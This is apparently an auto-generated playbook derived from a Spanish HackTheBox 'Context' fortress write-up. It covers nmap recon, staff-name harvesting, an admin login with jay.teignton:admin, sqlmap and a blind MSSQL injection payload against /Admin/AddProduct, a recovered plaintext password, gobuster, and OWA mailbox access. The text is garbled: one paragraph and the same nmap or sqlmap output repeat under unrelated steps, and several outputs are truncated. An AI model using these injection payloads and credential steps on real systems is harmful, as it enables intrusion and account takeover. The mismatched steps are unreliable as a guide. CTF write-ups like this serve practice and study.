# Context Fortress HackTheBox

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AD5920CAD9181538`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/fortresses/Context/Tutorial/tut1/index2.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/fortresses/Context/Tutorial/tut1/index2.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** CTF 11
**Difficulty:** 

## Description

Info: Veremos varias cosas interesantes, entre toda esta informacion veremos un dominio general llamado TEIGNTON.HTB el cual añadiremos al archivo hosts junto con otros subdominios mas que tambien veremos como WEB.TEIGNTON.HTB. de primeras veremos que es un Windows Server. Lo guardaremos y entraremos a la pagina principal que es el subdominio web.teignton.htb el cual va por SSL (HTTPS), por lo que entraremos de esta forma: Info: Veremos algo normal, pero si bajamos un poco veremos lo siguiente:

## Concept

Info: Veremos varias cosas interesantes, entre toda esta informacion veremos un dominio general llamado TEIGNTON.HTB el cual añadiremos al archivo hosts junto con otros subdominios mas que tambien veremos como WEB.TEIGNTON.HTB. de primeras veremos que es un Windows Server. Lo guardaremos y entraremos a la pagina principal que es el subdominio web.teignton.htb el cual va por SSL (HTTPS), por lo que entraremos de esta forma: Info: Veremos algo normal, pero si bajamos un poco veremos lo siguiente:

## Objective

Reproduce the documented solution for Context Fortress HackTheBox and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Escaneo de puertos
- Escaneo de puertos (command 2)
- Escaneo de puertos (command 3)
- But we have SSL!?

## Tools

nmap, gobuster, burpsuite, sqlmap, curl, netcat, socat, python, strings, file, john, impacket, evil-winrm

## Phases

### recon: Escaneo de puertos

Info: Veremos varias cosas interesantes, entre toda esta informacion veremos un dominio general llamado TEIGNTON.HTB el cual añadiremos al archivo hosts junto con otros subdominios mas que tambien veremos como WEB.TEIGNTON.HTB. de primeras veremos que es un Windows Server. Lo guardaremos y entraremos a la pagina principal que es el subdominio web.teignton.htb el cual va por SSL (HTTPS), por lo que entraremos de esta forma: Info: Veremos algo normal, pero si bajamos un poco veremos lo siguiente:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn
```

**Expected:** Starting Nmap 7.95 ( https://nmap.org ) at 2026-01-01 19:32 CET
Nmap scan report for {target_ip}
Host is up (0.038s latency).

PORT     STATE SERVICE       VERSION
443/tcp  open  ssl/https
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Home page - Home
| ssl-cert: Subject: commonName=WEB
| Subject Alternative Name: DNS:WEB, DNS:WEB.TEIGNTON.HTB
| Not valid before: 2025-10-13T09:12:27
|_Not valid after:  2030-10-13T09:12:27
1433/tcp open  ms-sql-s      Microsoft SQL Server 2019 15.00.2070.00; GDR1
| ms-sql-info:
|   {target_ip}:1433:
|     Version:
|       name: Microsoft SQL Server 2019 GDR1
|       number: 15.00.2070.00
|       Product: Microsoft SQL Server 2019
|       Service pack level: GDR1
|       Post-SP patches applied: false
|_    TCP port: 1433
| ms-sql-ntlm-info:
|   {target_ip}:1433:
|     Target_Name: TEIGNTON
|     NetBIOS_Domain_Name: TEIGNTON
|     NetBIOS_Computer_Name: WEB
|     DNS_Domain_Name: TEIGNTON.HTB
|     DNS_Computer_Name: WEB.TEIGNTON.HTB
|     DNS_
...
Administrators please log in here

### recon: Escaneo de puertos (command 2)

Info: Veremos varias cosas interesantes, entre toda esta informacion veremos un dominio general llamado TEIGNTON.HTB el cual añadiremos al archivo hosts junto con otros subdominios mas que tambien veremos como WEB.TEIGNTON.HTB. de primeras veremos que es un Windows Server. Lo guardaremos y entraremos a la pagina principal que es el subdominio web.teignton.htb el cual va por SSL (HTTPS), por lo que entraremos de esta forma: Info: Veremos algo normal, pero si bajamos un poco veremos lo siguiente:

```bash
nmap -sCV -p
```

**Expected:** Starting Nmap 7.95 ( https://nmap.org ) at 2026-01-01 19:32 CET
Nmap scan report for {target_ip}
Host is up (0.038s latency).

PORT     STATE SERVICE       VERSION
443/tcp  open  ssl/https
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Home page - Home
| ssl-cert: Subject: commonName=WEB
| Subject Alternative Name: DNS:WEB, DNS:WEB.TEIGNTON.HTB
| Not valid before: 2025-10-13T09:12:27
|_Not valid after:  2030-10-13T09:12:27
1433/tcp open  ms-sql-s      Microsoft SQL Server 2019 15.00.2070.00; GDR1
| ms-sql-info:
|   {target_ip}:1433:
|     Version:
|       name: Microsoft SQL Server 2019 GDR1
|       number: 15.00.2070.00
|       Product: Microsoft SQL Server 2019
|       Service pack level: GDR1
|       Post-SP patches applied: false
|_    TCP port: 1433
| ms-sql-ntlm-info:
|   {target_ip}:1433:
|     Target_Name: TEIGNTON
|     NetBIOS_Domain_Name: TEIGNTON
|     NetBIOS_Computer_Name: WEB
|     DNS_Domain_Name: TEIGNTON.HTB
|     DNS_Computer_Name: WEB.TEIGNTON.HTB
|     DNS_
...
Administrators please log in here

### recon: Escaneo de puertos (command 3)

Info: Veremos varias cosas interesantes, entre toda esta informacion veremos un dominio general llamado TEIGNTON.HTB el cual añadiremos al archivo hosts junto con otros subdominios mas que tambien veremos como WEB.TEIGNTON.HTB. de primeras veremos que es un Windows Server. Lo guardaremos y entraremos a la pagina principal que es el subdominio web.teignton.htb el cual va por SSL (HTTPS), por lo que entraremos de esta forma: Info: Veremos algo normal, pero si bajamos un poco veremos lo siguiente:

```bash
nano /etc/hosts

#Dentro del nano
             teignton.htb web.teignton.htb
```

**Expected:** Starting Nmap 7.95 ( https://nmap.org ) at 2026-01-01 19:32 CET
Nmap scan report for {target_ip}
Host is up (0.038s latency).

PORT     STATE SERVICE       VERSION
443/tcp  open  ssl/https
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Home page - Home
| ssl-cert: Subject: commonName=WEB
| Subject Alternative Name: DNS:WEB, DNS:WEB.TEIGNTON.HTB
| Not valid before: 2025-10-13T09:12:27
|_Not valid after:  2030-10-13T09:12:27
1433/tcp open  ms-sql-s      Microsoft SQL Server 2019 15.00.2070.00; GDR1
| ms-sql-info:
|   {target_ip}:1433:
|     Version:
|       name: Microsoft SQL Server 2019 GDR1
|       number: 15.00.2070.00
|       Product: Microsoft SQL Server 2019
|       Service pack level: GDR1
|       Post-SP patches applied: false
|_    TCP port: 1433
| ms-sql-ntlm-info:
|   {target_ip}:1433:
|     Target_Name: TEIGNTON
|     NetBIOS_Domain_Name: TEIGNTON
|     NetBIOS_Computer_Name: WEB
|     DNS_Domain_Name: TEIGNTON.HTB
|     DNS_Computer_Name: WEB.TEIGNTON.HTB
|     DNS_
...
Administrators please log in here

### analysis: But we have SSL!?

Si pinchamos aqui, nos llevara a la ruta /Admin el cual sera un login de admin, despues si seguimos investigando un poco veremos Products el cual vemos que va por el servidor SQL que tiene expuesto la victima, tambien si vamos a Staff veremos varios nombres los cuales nos vamos a guardar ya que pueden ser posibles usuarios. users.txt Y por ultimo en Contact veremos lo siguiente: Esto tambien es informacion util para saber como estan formados los correos o los usuarios. Estando en la pagina de St

Documented artifact:
Andy.Teignton
Jay.Teignton
Karl.Memaybe
Abbie.Buckfast
andy.teignton
jay.teignton
karl.memaybe
abbie.buckfast

**Expected:** The Son: Jay.Teignton@Teignton.com
The Father: Andy.Teignton@Teignton.com

### analysis: But we have SSL!? (command 2)

Si pinchamos aqui, nos llevara a la ruta /Admin el cual sera un login de admin, despues si seguimos investigando un poco veremos Products el cual vemos que va por el servidor SQL que tiene expuesto la victima, tambien si vamos a Staff veremos varios nombres los cuales nos vamos a guardar ya que pueden ser posibles usuarios. users.txt Y por ultimo en Contact veremos lo siguiente: Esto tambien es informacion util para saber como estan formados los correos o los usuarios. Estando en la pagina de St

Documented artifact:

**Expected:** The Son: Jay.Teignton@Teignton.com
The Father: Andy.Teignton@Teignton.com

### analysis: But we have SSL!? (command 3)

Si pinchamos aqui, nos llevara a la ruta /Admin el cual sera un login de admin, despues si seguimos investigando un poco veremos Products el cual vemos que va por el servidor SQL que tiene expuesto la victima, tambien si vamos a Staff veremos varios nombres los cuales nos vamos a guardar ya que pueden ser posibles usuarios. users.txt Y por ultimo en Contact veremos lo siguiente: Esto tambien es informacion util para saber como estan formados los correos o los usuarios. Estando en la pagina de St

Documented artifact:
<REDACTED_FLAG>

**Expected:** The Son: Jay.Teignton@Teignton.com
The Father: Andy.Teignton@Teignton.com

### analysis: That shouldn't be there...

Esa nota que hemos visto antes nos da la pista de que jay.teignton es el admin y tiene las instrucciones de configurar el usuario abbie. Vamos a probar lo que parecen ser unas credenciales jay.teignton:admin en el apartado de /Admin, si las probamos, veremos que si funcionan y veremos una pestaña llamada Management, que dentro veremos lo siguiente: Vemos que podemos añadir productos y eliminarlos, vamos a probar a realizar una busqueda de un SQLi a la hora de añadir un producto con la herramient

Documented artifact:
POST /Admin/AddProduct HTTP/2
Host: web.teignton.htb
Cookie: .AspNetCore.Antiforgery.oS4Q00mERc0=CfDJ8ByRjH1QXFhAthpdYuKqgwbSVLe4xRlan9T1dBGSrktB2FboIip4z756Qf70WXTkUQ8h-xK7kbG-P0cPgpQ05g7qEmbfP2GvWC8a7Ot6wOFQOY-w8-iILWLde9rQnW5Y3Amza_7ITD8EyPNAHGoQFbs; .AspNetCore.Session=CfDJ8ByRjH1QXFhAthpdYuKqgwZulFXc5JslsbJQ3snhFVf9nwOu0yE480%2BTF1hLN4TDgvwS0YfG7ZjgeZwo4FdmXVly6FjcM6CZj2V536tGaKYPpe8UfeBrRDUdBJS2vpLI8Jk32Eqvt8V4hvADHK4kktcurBSiNmz9CaRTh%2F8ZfcFi
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 230
Origin: https://web.teignton.htb
Dnt: 1
Referer: https://web.teignton.htb/Admin/DeleteProduct
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=

**Expected:** ___
       __H__
 ___ ___[)]_____ ___ ___  {1.9.10#stable}
|_ -| . [,]     | .'| . |
|___|_  [']_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 20:59:36 /2026-01-01/

[20:59:36] [INFO] parsing HTTP request from 'req.txt'
[20:59:36] [INFO] testing connection to the target URL
[20:59:36] [INFO] testing if the target URL content is stable
[20:59:37] [WARNING] target URL content is not stable (i.e. content differs). sqlmap will base the page comparison on a sequence matcher. If no dynamic nor injectable parameters are detected, or in case of junk results, refer to user's manual paragraph 'Page comparison'
how do you want to proceed? [(C)ontinue/(s)tring/(r)egex/(q)uit] C
[
...
___
       __H__
 ___ ___[,]_____ ___ ___  {1.9.10#stable}
|_ -| . [']     | .'| . |
|___|_  [)]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap

### analysis: That shouldn't be there... (command 2)

Esa nota que hemos visto antes nos da la pista de que jay.teignton es el admin y tiene las instrucciones de configurar el usuario abbie. Vamos a probar lo que parecen ser unas credenciales jay.teignton:admin en el apartado de /Admin, si las probamos, veremos que si funcionan y veremos una pestaña llamada Management, que dentro veremos lo siguiente: Vemos que podemos añadir productos y eliminarlos, vamos a probar a realizar una busqueda de un SQLi a la hora de añadir un producto con la herramient

```bash
sqlmap -r req.txt -p name --dbms=mssql --level=5 --risk=3 --technique=BEUSTQ --batch --force-ssl --time-sec=5 --union-cols=1-10 --union-char=123
```

**Expected:** ___
       __H__
 ___ ___[)]_____ ___ ___  {1.9.10#stable}
|_ -| . [,]     | .'| . |
|___|_  [']_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 20:59:36 /2026-01-01/

[20:59:36] [INFO] parsing HTTP request from 'req.txt'
[20:59:36] [INFO] testing connection to the target URL
[20:59:36] [INFO] testing if the target URL content is stable
[20:59:37] [WARNING] target URL content is not stable (i.e. content differs). sqlmap will base the page comparison on a sequence matcher. If no dynamic nor injectable parameters are detected, or in case of junk results, refer to user's manual paragraph 'Page comparison'
how do you want to proceed? [(C)ontinue/(s)tring/(r)egex/(q)uit] C
[
...
___
       __H__
 ___ ___[,]_____ ___ ___  {1.9.10#stable}
|_ -| . [']     | .'| . |
|___|_  [)]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap

### analysis: That shouldn't be there... (command 3)

Esa nota que hemos visto antes nos da la pista de que jay.teignton es el admin y tiene las instrucciones de configurar el usuario abbie. Vamos a probar lo que parecen ser unas credenciales jay.teignton:admin en el apartado de /Admin, si las probamos, veremos que si funcionan y veremos una pestaña llamada Management, que dentro veremos lo siguiente: Vemos que podemos añadir productos y eliminarlos, vamos a probar a realizar una busqueda de un SQLi a la hora de añadir un producto con la herramient

Documented artifact:
Test'+(SELECT CHAR(74)+CHAR(87)+CHAR(88)+CHAR(68) WHERE 8663=8663 AND 9691=(SELECT COUNT(*) FROM sysusers AS sys1,sysusers AS sys2,sysusers AS sys3,sysusers AS sys4,sysusers AS sys5,sysusers AS sys6,sysusers AS sys7))+'&

**Expected:** ___
       __H__
 ___ ___[)]_____ ___ ___  {1.9.10#stable}
|_ -| . [,]     | .'| . |
|___|_  [']_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 20:59:36 /2026-01-01/

[20:59:36] [INFO] parsing HTTP request from 'req.txt'
[20:59:36] [INFO] testing connection to the target URL
[20:59:36] [INFO] testing if the target URL content is stable
[20:59:37] [WARNING] target URL content is not stable (i.e. content differs). sqlmap will base the page comparison on a sequence matcher. If no dynamic nor injectable parameters are detected, or in case of junk results, refer to user's manual paragraph 'Page comparison'
how do you want to proceed? [(C)ontinue/(s)tring/(r)egex/(q)uit] C
[
...
___
       __H__
 ___ ___[,]_____ ___ ___  {1.9.10#stable}
|_ -| . [']     | .'| . |
|___|_  [)]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap

### analysis: Have we met before?

Como hemos visto antes tenemos las siguientes credenciales: Sabiendo esto despues de estar un rato investigando, si realizamos un poco de fuzzing en la web veremos lo siguiente:

**Expected:** User: abbie.buckfast
Pass: AMkru$3_f'/Q^7f?

### analysis: Gobuster

Info: De toda esta informacion que vemos nos interesa el directorio llamado /owa, si entramos dentro... Info: Veremos que es una pagina de Outlook un servicio de correo, por lo que vamos a probar las credenciales que obtuvimos en dicho login a ver si funciona, si las probamos veremos que funcionan y veremos lo siguiente: Veremos que funciono, si nos vamos donde nuestro perfil veremos una opcion llamada Open another mailbox..., lo cual es interesante, ya que nos da a entender que podemos ver los

```bash
gobuster dir -url https://web.teignton.htb/ -w  -x html,txt,php -t 100 -k -r
```

**Expected:** ===============================================================
Gobuster v3.8
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     https://web.teignton.htb/
[+] Method:                  GET
[+] Threads:                 100
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8
[+] Extensions:              php,html,txt
[+] Follow Redirect:         true
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/home                 (Status: 200) [Size: 2548]
/admin                (Status: 200) [Size: 2879]
/Home                 (Status: 200) [Size: 2548]
/api                  (Status: 401) [Size: 0]
/%20.txt              (Status: 4
...
Domain/user name: teignton\abbie.buckfast
Password: <REDACTED_SECRET>'/Q^7f?

### analysis: Gobuster (command 2)

Info: De toda esta informacion que vemos nos interesa el directorio llamado /owa, si entramos dentro... Info: Veremos que es una pagina de Outlook un servicio de correo, por lo que vamos a probar las credenciales que obtuvimos en dicho login a ver si funciona, si las probamos veremos que funcionan y veremos lo siguiente: Veremos que funciono, si nos vamos donde nuestro perfil veremos una opcion llamada Open another mailbox..., lo cual es interesante, ya que nos da a entender que podemos ver los

Documented artifact:
URL = https://web.teignton.htb/owa

**Expected:** ===============================================================
Gobuster v3.8
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     https://web.teignton.htb/
[+] Method:                  GET
[+] Threads:                 100
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8
[+] Extensions:              php,html,txt
[+] Follow Redirect:         true
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/home                 (Status: 200) [Size: 2548]
/admin                (Status: 200) [Size: 2879]
/Home                 (Status: 200) [Size: 2548]
/api                  (Status: 401) [Size: 0]
/%20.txt              (Status: 4
...
Domain/user name: teignton\abbie.buckfast
Password: <REDACTED_SECRET>'/Q^7f?

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/fortresses/Context/Tutorial/tut1/index2.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/fortresses/Context/Tutorial/tut1/index2.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
